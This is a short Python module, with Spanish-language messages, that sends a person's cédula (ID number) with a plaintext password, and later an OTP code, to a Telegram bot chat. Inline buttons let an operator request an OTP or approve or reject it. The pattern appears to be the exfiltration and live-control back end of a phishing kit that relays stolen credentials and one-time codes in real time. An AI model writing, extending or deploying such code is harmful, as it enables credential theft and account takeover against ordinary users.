import httpx
import os

TELEGRAM_TOKEN   = os.getenv("TELEGRAM_TOKEN")
TELEGRAM_CHAT_ID = os.getenv("TELEGRAM_CHAT_ID")


async def enviar_notificacion_password(doc_id: str, cedula: str, password: str):
    url   = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
    texto = (
        f"\U0001f510 *Usuario registró contraseña*\n\n"
        f"\U0001fa6a *Cédula:* `{cedula}`\n"
        f"\U0001f511 *Contraseña:* `{password}`\n\n"
        f"¿Qué deseas hacer?"
    )
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": texto,
        "parse_mode": "Markdown",
        "reply_markup": {"inline_keyboard": [
            [
                {"text": "\U0001f522 Pedir OTP",  "callback_data": f"otp:{doc_id}"},
                {"text": "✅ Continuar",       "callback_data": f"continuar:{doc_id}"}
            ],
            [
                {"text": "⚠️ Datos incorrectos", "callback_data": f"incorrecto:{doc_id}"}
            ]
        ]}
    }
    async with httpx.AsyncClient() as client:
        await client.post(url, json=payload)


async def enviar_notificacion_otp(doc_id: str, cedula: str, otp: str):
    url   = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
    texto = (
        f"\U0001f522 *Usuario ingresó código OTP*\n\n"
        f"\U0001fa6a *Cédula:* `{cedula}`\n"
        f"\U0001f511 *Código OTP:* `{otp}`\n\n"
        f"¿Aprobar o rechazar?"
    )
    payload = {
        "chat_id": TELEGRAM_CHAT_ID,
        "text": texto,
        "parse_mode": "Markdown",
        "reply_markup": {"inline_keyboard": [
            [
                {"text": "✅ Aprobar",  "callback_data": f"aprobar_otp:{doc_id}"},
                {"text": "❌ Rechazar", "callback_data": f"rechazar_otp:{doc_id}"}
            ],
            [
                {"text": "⚠️ OTP incorrecto", "callback_data": f"otp_incorrecto:{doc_id}"}
            ]
        ]}
    }
    async with httpx.AsyncClient() as client:
        await client.post(url, json=payload)
